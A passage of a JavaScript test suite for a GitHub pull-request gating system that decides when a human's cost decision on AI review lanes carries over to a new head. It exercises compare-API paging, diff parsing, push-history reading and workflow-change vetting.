  assert.equal((await later({ [OLD]: many(300), [HEAD]: many(300) })).link, null);
  const binary = { filename: "a.png", status: "modified" };
  assert.equal((await later({ [OLD]: net(binary), [HEAD]: net(binary) })).link, null);
  assert.equal((await later({ [OLD]: net(TF), [HEAD]: net(TF) }, { fail: `compare ${HEAD}` })).link, null);
  assert.equal((await later({ [OLD]: net(TF), [HEAD]: { status: "diverged" } })).link, null);
  for (const read of ["runs pr-review-hosted.yml", "runs pr-review-security-hosted.yml", "jobs 1", "notes 1", `compare ${OLD}`]) {
    assert.equal((await later({ [OLD]: net(TF), [HEAD]: net(TF) }, { fail: read })).link, null, read);
  }
  assert.equal((await later({ [OLD]: net(TF, TF), [HEAD]: net(TF, TF) })).link, null);
  const moved = { filename: "b.tf", status: "renamed", previous_filename: "a.tf" };
  assert.equal((await later({ [OLD]: net(moved), [HEAD]: net(moved) })).link, null);
  for (const base of ["-main", "a..b", "a b", "", "x".repeat(256), null]) {
    const odd = await later({ [OLD]: net(TF), [HEAD]: net(TF) }, { base });
    assert.equal(odd.link, null, String(base));
    assert.ok(!odd.reads.some((read) => read.startsWith("compare")), String(base));
  }
  assert.equal((await later({ [OLD]: net(TF), [HEAD]: net(TF) }, { base: "release/2.x" })).link, LINK);
});

test("a base merge over a range past the compare's 250 commits and 300 files carries, read in pages and from the diffs", async () => {
  const branch = chain(259, MAIN).map((commit, at) => (at === 258 ? { ...commit, sha: OLD } : commit));
  const then = { ...net(TF), commits: branch, total_commits: 259 };
  const now = { ...net(TF), commits: [...branch, { sha: HEAD, parents: [{ sha: OLD }, { sha: MAIN }] }], total_commits: 260 };
  const long = await later({ [OLD]: then, [HEAD]: now });
  assert.equal(long.link, LINK);
  assert.deepEqual(long.reads.filter((read) => read.startsWith(`compare ${HEAD}`)), [`compare ${HEAD}`, `compare ${HEAD} page 1`, `compare ${HEAD} page 2`, `compare ${HEAD} page 3`]);
  assert.equal((await later({ [OLD]: then, [HEAD]: { ...now, total_commits: 261 } })).link, null, "a page shorter than total_commits");
  assert.equal((await later({ [OLD]: then, [HEAD]: now }, { fail: `compare ${HEAD} page 2` })).link, null, "a page that does not read");
  const vetted = { [LISTED.merge_base_commit.sha]: LISTING.workflows, [OLD]: LISTING.workflows };
  const wide = (diffs, changed) => later({ [OLD]: { ...then, ...LISTED, commits: branch, total_commits: 259 }, [HEAD]: { ...now, ...LISTED, commits: now.commits, total_commits: 260 } }, { listings: vetted, diffs, changed });
  assert.equal((await wide({ [OLD]: DIFF_TEXT, [HEAD]: DIFF_TEXT }, 301)).link, LINK);
  assert.equal((await wide({ [OLD]: DIFF_TEXT, [HEAD]: DIFF_TEXT }, 302)).link, null, "a diff naming fewer files than the pull request changes");
  assert.equal((await wide({ [OLD]: DIFF_TEXT, [HEAD]: "not a diff" }, 301)).link, null, "a diff that does not parse");
  assert.equal((await wide({ [OLD]: DIFF_TEXT }, 301)).link, null, "a diff that does not read");
});

test("at the decided head the decision carries with no net-change compare", async () => {
  const { link, reads } = await decide();
  assert.equal(link, LINK);
  assert.deepEqual(
    reads.filter((read) => read.startsWith("compare")),
    [`compare ${HEAD}`],
  );
  assert.equal((await decide(undefined, { base: "" })).link, null);
});

test("with no cost hold notice before the decision nothing carries, even at the same head", async () => {
  const own = "https://github.com/owner/repo/pull/99#issuecomment-7";
  const row = comment({ issue_url: "https://api.github.com/repos/owner/repo/issues/99", body: `**Decision recorded.** Cost: approve it.${PROOF}`});
  for (const options of [{ row, closing: [] }, {}]) {
    const { link, reads } = await decide(options.row ? own : undefined, { ...options, runs: [] });
    assert.equal(link, null);
    assert.deepEqual(reads.slice(-2), ["runs pr-review-hosted.yml", "runs pr-review-security-hosted.yml"]);
  }
});

test("the decided head is read from the lanes' check-run notices, never from a comment", async () => {
  const { reads } = await decide();
  assert.ok(!reads.some((read) => /\/issues\/99\/comments/.test(read)), reads.join(", "));
  const { github, reads: all } = world();
  const seen = [];
  const actions = async (method, path, body) => {
    seen.push(path);
    return github(method, path, body);
  };
  const plain = async (method, path, body) => {
    assert.ok(!/\/actions\/|\/check-runs\//.test(path), path);
    return github(method, path, body);
  };
  assert.equal(await costDecision(plain, REPO, 99, `Closes #40\n\n${LINK}`, HUMANS, HEAD, actions), LINK);
  assert.ok(seen.some((path) => path.includes("/actions/workflows/")) && seen.some((path) => path.includes("/check-runs/")), seen.join(", "));
  assert.ok(all.includes("edited"));
});

test("the decision is the newest on the pull request, else the newest on its linked issue", async () => {
  const onPull = (id) => `https://github.com/owner/repo/pull/99#issuecomment-${id}`;
  const rows = {
    7: comment({ created_at: "2026-10-22T12:00:00Z" }),
    8: comment({ issue_url: "https://api.github.com/repos/owner/repo/issues/99", created_at: "2026-10-22T11:00:00Z", node_id: "IC_7" }),
    9: comment({ issue_url: "https://api.github.com/repos/owner/repo/issues/99", created_at: "2026-10-22T11:30:00Z", node_id: "IC_7" }),
  };
  const pick = async (body, runs) => {
    const { github: base } = world({ runs, compares: { [OLD]: net(TF), [HEAD]: net(TF, { filename: "b.tf", status: "added", patch: "+b" }) } });
    const github = async (method, path, data) => {
      const id = /\/issues\/comments\/([0-9]+)$/.exec(path)?.[1];
      return id ? rows[id] : base(method, path, data);
    };
    return costDecision(github, REPO, 99, body, HUMANS, HEAD);
  };
  const all = `Closes #40\n${LINK}\n${onPull(8)}\n${onPull(9)}`;
  assert.equal(await pick(all, [laneRun(HEAD, "2026-10-22T11:15:00Z")]), onPull(9));
  assert.equal(await pick(all, [laneRun(HEAD, "2026-10-22T10:00:00Z", { created: "2026-10-22T09:50:00Z" }), laneRun(OLD, "2026-10-22T11:15:00Z")]), null);
  assert.equal(await pick(`Closes #40\n${LINK}`, [laneRun(HEAD)]), LINK);
  rows[9] = { ...rows[9], body: "**Decision recorded.** Cost: approve it." };
  const missing = [];
  const { github: base } = world({ runs: [laneRun(HEAD, "2026-10-22T11:15:00Z")] });
  const github = async (method, path, data) => {
    const id = /\/issues\/comments\/([0-9]+)$/.exec(path)?.[1];
    return id ? rows[id] : base(method, path, data);
  };
  assert.equal(await costDecision(github, REPO, 99, `Closes #40\n${LINK}\n${onPull(9)}`, HUMANS, HEAD, github, missing), null);
  assert.equal(missing.length, 1);
  assert.equal(await pick(`Closes #40\n${LINK}`, [laneRun(HEAD)]), LINK);
});

test("the decided head is the newest cost notice a lane's status job recorded before the decision", async () => {
  const same = { [OLD]: net(TF), [HEAD]: net(TF, { filename: "b.tf", status: "added", patch: "+b" }) };
  const runs = (...extra) => decide(undefined, { runs: [laneRun(OLD), ...extra], compares: same });
  assert.equal((await decide(undefined, { runs: [laneRun(HEAD, "2026-10-22T10:40:00Z"), laneRun(OLD, "2026-10-22T11:30:00Z")], compares: same })).link, null);
  assert.equal((await runs(laneRun(HEAD, "2026-10-22T11:30:00Z"))).link, LINK);
  assert.equal((await runs(laneRun(HEAD, "2026-10-22T11:30:00Z", { lane: "pr-review-security-hosted.yml" }))).link, LINK);
  assert.equal((await runs(laneRun(HEAD, "2026-10-22T11:30:00Z", { criteria: "cost,trust-gate" }))).link, LINK);
  assert.equal((await runs(laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "pr-review / review-status" }))).link, LINK);
  assert.equal((await runs(laneRun(HEAD, "2026-10-22T11:30:00Z", { lane: "pr-review-security-hosted.yml", job: "pr-review-security / review-status" }))).link, LINK);
  for (const [lane, job] of [
    ["pr-review-hosted.yml", "PR Review / Status"],
    ["pr-review-hosted.yml", "pr-review / Status"],
    ["pr-review-security-hosted.yml", "PR Review Security / Status"],
    ["pr-review-security-hosted.yml", "pr-review-security / Status"],
    ["pr-review-hosted.yml", "PR Review / Publish Review"],
    ["pr-review-hosted.yml", "pr-review / Publish Review"],
    ["pr-review-security-hosted.yml", "PR Review Security / Publish Review"],
    ["pr-review-security-hosted.yml", "pr-review-security / Publish Review"],
  ]) {
    assert.equal((await runs(laneRun(HEAD, "2026-10-22T11:30:00Z", { lane, job }))).link, LINK, job);
  }
  for (const [name, extra] of Object.entries({
    "the other lane's planned status job name": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "PR Review Security / Publish Review" }),
    "the planned status job's bare name": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "Publish Review" }),
    "the planned status job under another caller job": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "other / Publish Review" }),
    "the other lane's Title Case status job name": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "PR Review Security / Status" }),
    "the Title Case status job's bare name": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "Status" }),
    "the Title Case status job under another caller job": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "other / Status" }),
    "pr-review.yml's Title Case job": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "pr-review / Claude" }),
    "a job done after the decision": laneRun(HEAD, "2026-10-22T12:30:00Z"),
    "a run started after the decision": laneRun(HEAD, "2026-10-22T11:30:00Z", { created: "2026-10-22T12:10:00Z" }),
    "a job other than the status job": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "PR Review / review-key" }),
    "the other lane's status job name": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: CHECKS["pr-review-security-hosted.yml"] }),
    "the status job's retired name": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "pr-review / claude-review-status" }),
    "the security status job's retired name": laneRun(HEAD, "2026-10-22T11:30:00Z", { lane: "pr-review-security-hosted.yml", job: "pr-review-security / security-review" }),
    "the status job's name under another caller job": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "other / review-status" }),
    "the status job's bare name": laneRun(HEAD, "2026-10-22T11:30:00Z", { job: "review-status" }),
    "a notice naming another head than its run's": laneRun(OLD, "2026-10-22T11:30:00Z", { notice: HEAD }),
    "a notice without cost": laneRun(HEAD, "2026-10-22T11:30:00Z", { criteria: "trust-gate" }),
    "a run whose head is in another repository": laneRun(HEAD, "2026-10-22T11:30:00Z", { repo: "fork/repo" }),
    "a run with no head repository": laneRun(HEAD, "2026-10-22T11:30:00Z", { repo: null }),
  })) {
    assert.equal((await runs(extra)).link, null, name);
  }
  assert.equal((await runs(laneRun(HEAD, "2026-10-22T11:00:00Z", { lane: "pr-review-security-hosted.yml" }))).link, null);
  const late = await decide(undefined, { runs: [laneRun(HEAD), laneRun(OLD, "2026-10-22T12:30:00Z", { created: "2026-10-22T12:10:00Z" })] });
  assert.ok(!late.reads.includes("jobs 2"), late.reads.join(", "));
});

test("a lane run on a head that changes a review-lane workflow, or whose compare cannot vet it, decides nothing", async () => {
  for (const [name, answer] of Object.entries({
    "the code lane's workflow": net(TF, { filename: ".github/workflows/pr-review-hosted.yml" }),
    "the security lane's workflow": net({ filename: ".github/workflows/pr-review-security-hosted.yml" }),
    "300 files": net(...Array.from({ length: 300 }, (_, i) => ({ filename: `f${i}` }))),
    "no file list": { status: "diverged" },
  })) {
    assert.equal((await decide(undefined, { compares: { [HEAD]: answer } })).link, null, name);
    const mixed = await decide(undefined, { runs: [laneRun(OLD, "2026-10-22T10:40:00Z"), laneRun(HEAD)], compares: { [OLD]: answer } });
    assert.equal(mixed.link, null, name);
  }
});

test("a head pushed between the decided head and the decision with no run of every lane keeps the hold", async () => {
  const NEW = "1111111111111111111111111111111111111111";
  const same = { [OLD]: net(TF), [HEAD]: net(TF) };
  const history = (...moves) => newestFirst([push(OLD, "2026-10-22T10:25:00Z"), ...moves]);
  const plain = (sha, lane) => laneRun(sha, "2026-10-22T11:20:00Z", { criteria: "trust-gate", lane, created: "2026-10-22T11:12:00Z" });
  const carried = (runs, activity, options = {}) => decide(undefined, { runs: [laneRun(OLD), ...runs], compares: same, activity, ...options });
  const both = [plain(NEW, "pr-review-hosted.yml"), plain(NEW, "pr-review-security-hosted.yml")];
  assert.equal((await carried(both, history(push(NEW, "2026-10-22T11:10:00Z")))).link, LINK);
  assert.equal((await carried([], history(push(NEW, "2026-10-22T12:10:00Z")))).link, LINK);
  for (const [name, runs] of Object.entries({
    "both lanes' runs deleted": [],
    "the code lane's run deleted": [plain(NEW, "pr-review-security-hosted.yml")],
    "the security lane's run deleted": [plain(NEW, "pr-review-hosted.yml")],
    "a run started only after the decision": both.map((run) => ({ ...run, created: "2026-10-22T12:05:00Z" })),
    "a run whose head is in another repository": both.map((run) => ({ ...run, repo: "fork/repo" })),
  })) {
    const kept = await carried(runs, history(push(NEW, "2026-10-22T11:10:00Z")));
    assert.equal(kept.link, null, name);
    assert.ok(kept.reads.includes("activity"), name);
  }
  const back = history(push(NEW, "2026-10-22T11:10:00Z"), push(OLD, "2026-10-22T12:30:00Z"));
  assert.equal((await carried([], back, { head: OLD })).link, null);
  assert.equal((await carried(both, [push(NEW, "2026-10-22T11:10:00Z")])).link, null);
  assert.equal((await carried(both, [push(OLD, "2026-10-22T12:30:00Z")])).link, null);
  assert.equal((await carried(both, history(), { fail: "activity" })).link, null);
  assert.equal((await carried(both, { message: "Not Found" })).link, null);
});

test("the head branch's push history is read past its first page", async () => {
  const NEW = "1111111111111111111111111111111111111111";
  const same = { [OLD]: net(TF), [HEAD]: net(TF) };
  const carried = (activity, options = {}) => decide(undefined, { runs: [laneRun(OLD)], compares: same, activity, ...options });
  const after = Array.from({ length: 149 }, (_, i) => push(NEW, new Date(Date.parse("2026-10-22T12:10:00Z") + i * 1000).toISOString()));
  const long = newestFirst([...after, push(OLD, "2026-10-22T10:25:00Z")]);
  const kept = await carried(long);
  assert.equal(kept.link, LINK);
  assert.deepEqual(kept.reads.filter((read) => read.startsWith("activity")), ["activity", "activity 2"]);
  const gap = newestFirst([...after.slice(0, 118), push(NEW, "2026-10-22T11:10:00Z"), push(OLD, "2026-10-22T10:25:00Z")]);
  assert.equal(gap[118].timestamp, "2026-10-22T11:10:00Z");
  assert.equal((await carried(gap)).link, null);
  assert.equal((await carried(long, { fail: "activity 2" })).link, null);
});

test("branchActivity follows the Link cursor, and fails closed on a bad page or cursor", async () => {
  const LINKED = Symbol.for("github.link");
  const page = (rows, next) => Object.defineProperty(rows, LINKED, { value: next === undefined ? null : `<https://api.github.com/repositories/1/activity?after=${next}>; rel="next", <https://api.github.com/x?before=z>; rel="prev"` });
  const reader = (answers) => {
    const paths = [];
    const read = async (_method, path) => {
      paths.push(path);
      const answer = answers[paths.length - 1];
      if (answer instanceof Error) throw answer;
      return answer;
    };
    return { read, paths };
  };
  const full = (from = 0) => Array.from({ length: 100 }, (_, i) => ({ id: from + i }));
  const first = "/repos/o/r/activity?ref=refs%2Fheads%2Fchore%2Fstandards-sync&direction=desc&per_page=100";
  const two = reader([page(full(), "Y3Vy%2Bc29y"), page([{ id: 100 }])]);
  assert.deepEqual(await holdsModule.branchActivity(two.read, "o/r", "chore/standards-sync"), [...full(), { id: 100 }]);
  assert.deepEqual(two.paths, [first, `${first}&after=Y3Vy%2Bc29y`]);
  await assert.rejects(holdsModule.branchActivity(reader([page(full())]).read, "o/r", "b"), /full page with no next link/);
  await assert.rejects(holdsModule.branchActivity(reader([page(full(), "a"), page(full(100))]).read, "o/r", "b"), /full page with no next link/);
  assert.equal(await holdsModule.branchActivity(reader([page(full(), "a"), { message: "Not Found" }]).read, "o/r", "b"), null);
  assert.equal(await holdsModule.branchActivity(reader([page(full(), "a"), null]).read, "o/r", "b"), null);
  await assert.rejects(holdsModule.branchActivity(reader([page(full(), "a"), new Error("502")]).read, "o/r", "b"), /502/);
  await assert.rejects(holdsModule.branchActivity(reader([Object.defineProperty(full(), LINKED, { value: '<https://api.github.com/x>; rel="next"' })]).read, "o/r", "b"), /no new page/);
  await assert.rejects(holdsModule.branchActivity(reader([page(full(), "a"), page(full(), "a")]).read, "o/r", "b"), /no new page/);
  const twenty = reader(Array.from({ length: 20 }, (_, i) => (i < 19 ? page(full(i * 100), `c${i}`) : page([{ id: 1900 }]))));
  assert.equal((await holdsModule.branchActivity(twenty.read, "o/r", "b")).length, 1901);
  const more = reader(Array.from({ length: 21 }, (_, i) => page(full(i * 100), `c${i}`)));
  await assert.rejects(holdsModule.branchActivity(more.read, "o/r", "b"), /runs past 20 pages/);
  assert.equal(more.paths.length, 20);
});

test("unranHead names the first head pushed after the decided head with no run of every lane", () => {
  const NEW = "1111111111111111111111111111111111111111";
  const at = "2026-10-22T12:00:00Z";
  const moves = [push(NEW, "2026-10-22T11:10:00Z"), { ...push("0".repeat(40), "2026-10-22T11:05:00Z"), activity_type: "branch_deletion" }, push(OLD, "2026-10-22T10:25:00Z")];
  assert.equal(unranHead(moves, [[OLD, NEW], [NEW]], OLD, at), null);
  assert.match(unranHead(moves, [[OLD], [NEW]], OLD, at), new RegExp(NEW));
  assert.match(unranHead(moves, [[OLD, NEW]], OLD, at), /every review lane/);
  assert.match(unranHead(moves, null, OLD, at), /every review lane/);
  assert.match(unranHead(moves, [[NEW], [NEW]], HEAD, at), /no push of/);
  assert.match(unranHead(moves, [[NEW], [NEW]], OLD, "not a time"), /no push of/);
  assert.match(unranHead([{ after: NEW, timestamp: "soon" }, ...moves], [[NEW], [NEW]], OLD, at), /unreadable/);
  assert.match(unranHead("nope", [[], []], OLD, at), /unreadable/);
  assert.equal(unranHead([push(OLD, "2026-10-22T11:30:00Z"), ...moves], [[OLD], [OLD]], OLD, at), null);
});

const LISTING = JSON.parse(readFileSync(new URL("./fixtures/contents-listing.json", import.meta.url), "utf8"));
const relisted = (entries, changes = {}) => entries.flatMap((entry) => (!(entry.name in changes) ? [entry] : changes[entry.name] === null ? [] : [{ ...entry, sha: changes[entry.name] }]));
const MANY = Array.from({ length: 300 }, (_, i) => ({ filename: `f${i}` }));

test("laneChangeIn reads a compare past its 300-file list as the review-lane workflows' blobs at the merge base and head", async () => {
  const BASE = "3".repeat(40);
  const AT = "4".repeat(40);
  const many = { ...net(...MANY), merge_base_commit: { sha: BASE } };
  const reader = (byRef) => {
    const paths = [];
    const read = async (method, path) => {
      paths.push(path);
      const ref = /^\/repos\/o\/r\/contents\/\.github\/workflows\?ref=([0-9a-f]{40})$/.exec(path)?.[1];
      if (method !== "GET" || !(ref in byRef)) throw new Error(`GET ${path} failed with status 404`);
      return structuredClone(byRef[ref]);
    };
    return { read, paths };
  };
  const headListing = relisted(LISTING.workflows, { "pr-dispatch-feedback.yml": "d".repeat(40) });
  assert.notDeepEqual(headListing, LISTING.workflows, "fixture change must alter a non-lane workflow entry");
  const same = reader({ [BASE]: LISTING.workflows, [AT]: headListing });
  assert.equal(await laneChangeIn(same.read, "o/r", many, AT), null, "another workflow's change is not a lane change");
  assert.equal(same.paths.length, 2, "one listing at each end");
  const edited = reader({ [BASE]: LISTING.workflows, [AT]: relisted(LISTING.workflows, { "pr-review-security-hosted.yml": "e".repeat(40) }) });
  assert.equal(await laneChangeIn(edited.read, "o/r", many, AT), "a review-lane workflow");
  const added = reader({ [BASE]: relisted(LISTING.workflows, { "pr-review-hosted.yml": null }), [AT]: LISTING.workflows });
  assert.equal(await laneChangeIn(added.read, "o/r", many, AT), "a review-lane workflow", "a lane workflow new since the merge base is a change");
  assert.equal(await laneChangeIn(same.read, "o/r", { ...many, merge_base_commit: undefined }, AT), "too many files", "no merge base keeps the cap's answer");
  await assert.rejects(laneChangeIn(reader({ [BASE]: LISTING.workflows }).read, "o/r", many, AT), /404/, "an unread listing decides nothing");
  assert.equal(await laneChangeIn(same.read, "o/r", net(TF), AT), null);
  assert.equal(same.paths.length, 2, "a listed compare reads no tree");
});

test("a cost decision carries to a lane run on a 300-file head whose review-lane workflows match at its merge base", async () => {
  const BASE = "3".repeat(40);
  const compares = { [HEAD]: { ...net(TF, ...MANY), merge_base_commit: { sha: BASE } } };
  const headListing = relisted(LISTING.workflows, { "pr-dispatch-feedback.yml": "d".repeat(40) });
  assert.notDeepEqual(headListing, LISTING.workflows, "fixture change must alter a non-lane workflow entry");
  const unchanged = { [BASE]: LISTING.workflows, [HEAD]: headListing };
  const carried = await decide(undefined, { compares, listings: unchanged });
  assert.equal(carried.link, LINK, "the vetted head carries the decision");
  assert.ok(carried.reads.includes(`listing ${BASE}`) && carried.reads.includes(`listing ${HEAD}`), carried.reads.join(", "));
  const edited = { ...unchanged, [HEAD]: relisted(LISTING.workflows, { "pr-review-hosted.yml": "e".repeat(40) }) };
  assert.equal((await decide(undefined, { compares, listings: edited })).link, null, "a changed lane workflow vets nothing");
});

test("laneChange, costNotices and decidedHead", () => {
  assert.equal(laneChange(net(TF)), null);
  assert.equal(laneChange(net({ filename: ".github/workflows/pr-review-hosted.yml" })), "a review-lane workflow");
  assert.equal(laneChange(net(...Array.from({ length: 300 }, (_, i) => ({ filename: `f${i}` })))), "too many files");
  assert.equal(laneChange(null), "no file list");
  const note = (message, level = "notice") => ({ annotation_level: level, message });
  const at = "2026-10-22T11:00:00Z";
  assert.deepEqual(costNotices([note(`claude-lane-hold lane=claude-review sha=${HEAD} criteria=critical-security,cost label=needs-human`)], HEAD, at), [{ sha: HEAD, at }]);
  for (const [name, row] of Object.entries({
    "another head": note(`claude-lane-hold lane=claude-review sha=${OLD} criteria=cost label=needs-human`),
    "a warning": note(`claude-lane-hold lane=claude-review sha=${HEAD} criteria=cost label=needs-human`, "warning"),
    "no label": note(`claude-lane-hold lane=claude-review sha=${HEAD} criteria=cost`),
    "not cost": note(`claude-lane-hold lane=claude-review sha=${HEAD} criteria=critical-security label=needs-human`),
    "not first": note(`x claude-lane-hold lane=claude-review sha=${HEAD} criteria=cost label=needs-human`),
  })) {
    assert.deepEqual(costNotices([row], HEAD, at), [], name);
  }
  assert.deepEqual(costNotices(null, HEAD, at), []);
  const n = (sha, when) => ({ sha, at: when });
  assert.equal(decidedHead([n(OLD, "2026-10-22T10:00:00Z"), n(HEAD, "2026-10-22T11:00:00Z")], "2026-10-22T12:00:00Z"), HEAD);
  assert.equal(decidedHead([n(OLD, "2026-10-22T10:00:00Z"), n(HEAD, "2026-10-22T12:00:00Z")], "2026-10-22T12:00:00Z"), OLD);
  assert.equal(decidedHead([n(OLD, at), n(HEAD, at)], "2026-10-22T12:00:00Z"), null);
  assert.equal(decidedHead([n(HEAD, at), n(HEAD, at)], "2026-10-22T12:00:00Z"), HEAD);
  assert.equal(decidedHead([], "2026-10-22T12:00:00Z"), null);
  assert.equal(decidedHead([n(HEAD, at)], null), null);
});

test("sameNetChange compares filename, status, previous_filename and patch", () => {
  assert.equal(sameNetChange(net(TF), net({ ...TF })), true);
  assert.equal(sameNetChange(net(), net()), true);
  assert.equal(sameNetChange(net(TF), net({ ...TF, previous_filename: "x.tf" })), false);
  assert.equal(sameNetChange(null, net(TF)), false);
});

const DELETED = ".changes/user-interface/chore-comment-sweep-v060-a9938050.md";
const ADDED = ".changes/ai-slop/chore-comment-sweep-rem-2-94b10088.md";
const cutShort = (text, sections) => text.split(/^(?=diff --git )/m).slice(0, -sections).join("");
const bumped = (text) => text.replace("+bump: patch\n", "+bump: minor\n");

test("diffFiles reads every section of a compare's diff text in the compare file-list shape", () => {
  const files = diffFiles(DIFF_TEXT);
  assert.equal(files.length, 301);
  const named = (name) => files.find((f) => f.filename === name);
  assert.deepEqual(named(ADDED), { filename: ADDED, status: "added", modes: ["new file mode 100644"], patch: "@@ -0,0 +1,7 @@\n+---\n+bump: patch\n+---" });
  assert.deepEqual(diffFiles("diff --git a/old.md b/new.md\nsimilarity index 100%\nrename from old.md\nrename to new.md\n"), [{ filename: "new.md", status: "renamed", previous_filename: "old.md", patch: "", modes: [] }]);
  assert.equal(named(DELETED).status, "removed");
  assert.ok(named(DELETED).patch.startsWith("@@ -1,5 +0,0 @@\n----\n-bump: none\n----"), "a removed `---` line stays in the hunk");
});

test("diffFiles refuses text it cannot name and keeps a binary file patchless", () => {
  assert.equal(diffFiles(`index 1..2\n${DIFF_TEXT}`), null, "text before the first section");
  assert.equal(diffFiles('diff --git "a/sp\\303\\251cial" "b/sp\\303\\251cial"\nindex 1..2 100644\n--- "a/sp\\303\\251cial"\n+++ "b/sp\\303\\251cial"\n@@ -1 +1 @@\n-a\n+b\n'), null, "a quoted path");
  assert.equal(diffFiles("diff --git a/x b/x\nsome header\n"), null, "an unknown header line");
  assert.deepEqual(diffFiles("diff --git a/logo.png b/logo.png\nindex 1..2 100644\nBinary files a/logo.png and b/logo.png differ\n"), [{ filename: "logo.png", status: "modified", modes: [] }]);
  assert.deepEqual(diffFiles("diff --git a/run.sh b/run.sh\nold mode 100644\nnew mode 100755\n"), [{ filename: "run.sh", status: "changed", modes: ["old mode 100644", "new mode 100755"], patch: "" }]);
});

test("a listing at the compare API's 300 files is the same net change only on its two diffs", () => {
  assert.equal(LISTED.files.length, 300);
  assert.equal(needsDiff(LISTED), true);
  assert.equal(needsDiff(net(TF)), false);
  assert.equal(sameNetChange(LISTED, LISTED), false, "the listing alone may hide a file");
  assert.equal(sameNetChange(LISTED, LISTED, [DIFF_TEXT, DIFF_TEXT]), true);
  assert.notEqual(bumped(DIFF_TEXT), DIFF_TEXT);
  assert.equal(sameNetChange(LISTED, LISTED, [DIFF_TEXT, bumped(DIFF_TEXT)]), false, "one changed line");
  assert.equal(sameNetChange(LISTED, LISTED, [DIFF_TEXT, `${DIFF_TEXT}diff --git a/run.sh b/run.sh\nold mode 100644\nnew mode 100755\n`]), false, "a file more");
  const none = { files: [] };
  const modeOnly = (mode) => `diff --git a/run.sh b/run.sh\nold mode 100644\nnew mode ${mode}\n`;
  assert.equal(sameNetChange(none, none, [modeOnly("100755"), modeOnly("100755")]), true);
  assert.equal(sameNetChange(none, none, [modeOnly("100755"), modeOnly("120000")]), false, "a mode the listing never reports");
  const binary = "diff --git a/logo.png b/logo.png\nindex 1..2 100644\nBinary files a/logo.png and b/logo.png differ\n";
  assert.equal(sameNetChange(none, none, [binary, binary]), false, "a binary change shows no patch to compare");
  assert.equal(baseMergeCarry(atOld(LISTED.files), merged(LISTED.files), OLD, [MAIN], [DIFF_TEXT, DIFF_TEXT], 301), true);
  assert.equal(baseMergeCarry(atOld(LISTED.files), merged(LISTED.files), OLD, [MAIN]), false);
});

test("two diffs cut short of the pull request's changed files, or of the files their listings name, carry nothing", () => {
  const one = cutShort(DIFF_TEXT, 1);
  assert.equal(baseMergeCarry(atOld(LISTED.files), merged(LISTED.files), OLD, [MAIN], [one, one], 301), false, "300 files against 301 changed");
  assert.equal(baseMergeCarry(atOld(LISTED.files), merged(LISTED.files), OLD, [MAIN], [DIFF_TEXT, DIFF_TEXT]), false, "no changed-file count");
  const two = cutShort(DIFF_TEXT, 2);
  assert.equal(sameNetChange(LISTED, LISTED, [two, two]), false, "a diff missing a file the listing names");
});

test("wholeCompare pages the commits past the unpaged 250 and reads the files from the diff past 300", async () => {
  const reads = [];
  const read = async (path) => {
    reads.push(path);
    return { "/c/a...b?per_page=100&page=1": LISTED, "/c/a...b?per_page=100&page=2": PAGE_TWO }[path];
  };
  const whole = await wholeCompare(read, async (path) => (reads.push(`diff ${path}`), DIFF_TEXT), "/c/a...b");
  assert.equal(whole.total_commits, 150);
  assert.equal(whole.commits.length, 150);
  assert.deepEqual(whole.commits, [...LISTED.commits, ...PAGE_TWO.commits]);
  assert.equal(whole.files.length, 301);
  assert.deepEqual(reads, ["/c/a...b?per_page=100&page=1", "/c/a...b?per_page=100&page=2", "diff /c/a...b"]);
  const pages = [];
  const short = await wholeCompare(async (path) => (pages.push(path), path.endsWith("page=1") ? LISTED : { commits: PAGE_TWO.commits.slice(1) }), async () => DIFF_TEXT, "/c/a...b");
  assert.equal(short.commits.length, 149, "a page short of the total stays short");
  assert.equal(pages.length, 2, "the read stops at a page short of 100");
  await assert.rejects(wholeCompare(async (path) => (path.endsWith("page=1") ? LISTED : PAGE_TWO), async () => "not a diff", "/c/a...b"), /does not parse/);
  await assert.rejects(wholeCompare(async (path) => (path.endsWith("page=1") ? LISTED : PAGE_TWO), async () => cutShort(DIFF_TEXT, 2), "/c/a...b"), /names fewer files than its listing/);
  assert.deepEqual(diffFiles(""), []);
  await assert.rejects(wholeCompare(async (path) => (path.endsWith("page=1") ? LISTED : PAGE_TWO), async () => "", "/c/a...b"), /names fewer files than its listing/, "an empty diff body");
  const small = { ...PAGE_TWO, total_commits: 50, files: [TF] };
  assert.deepEqual(await wholeCompare(async () => small, async () => assert.fail("a listing under 300 needs no diff"), "/c/a...b"), small);
});

test("linkHold binds a pass to the issue and link kind it judged", () => {
  const closes = (...numbers) => ({ totalCount: numbers.length, nodes: numbers.map((number) => ({ number, repository: { nameWithOwner: "o/r" } })) });
  const record = (number, spec_kind) => ({ linked_issues: [{ number }], ...(spec_kind ? { spec_kind } : {}) });
  assert.equal(linkHold(record(5, "closes"), "Closes #5", closes(5), "o/r"), null);
  assert.equal(linkHold(record(5), "Closes #5", closes(5), "O/R"), null);
  assert.equal(linkHold(record(5, "refs"), "Refs: #5\n\n## Summary", closes(), "o/r"), null);
  assert.match(linkHold(record(5, "refs"), "Closes #6", closes(6), "o/r"), /link changed since pr-verify passed it: it closes #6, and the pass judged #5 \(refs\)/);
  assert.match(linkHold(record(5, "refs"), "Closes #5", closes(5), "o/r"), /link changed/);
  assert.match(linkHold(record(5, "closes"), "Refs: #5", closes(), "o/r"), /link changed/);
  assert.match(linkHold(record(5, "refs"), "Refs: #6", closes(), "o/r"), /refs #6, and the pass judged #5/);
  assert.equal(linkHold(record(5, "refs"), "Refs: #5\nRefs: #6", closes(), "o/r"), null);
  assert.equal(linkHold(record(5, "closes"), "Closes #5", closes(5, 6), "o/r"), null);
  assert.match(linkHold(record(5, "closes"), "Closes #6", closes(6, 7), "o/r"), /it closes #6, #7, and the pass judged #5/);
  assert.match(linkHold(record(5, "closes"), "", closes(), "o/r"), /it refs no issue, and the pass judged #5 \(closes\)/);
  assert.match(linkHold(record(5, "refs"), "## Summary", closes(), "o/r"), /it refs no issue, and the pass judged #5 \(refs\)/);
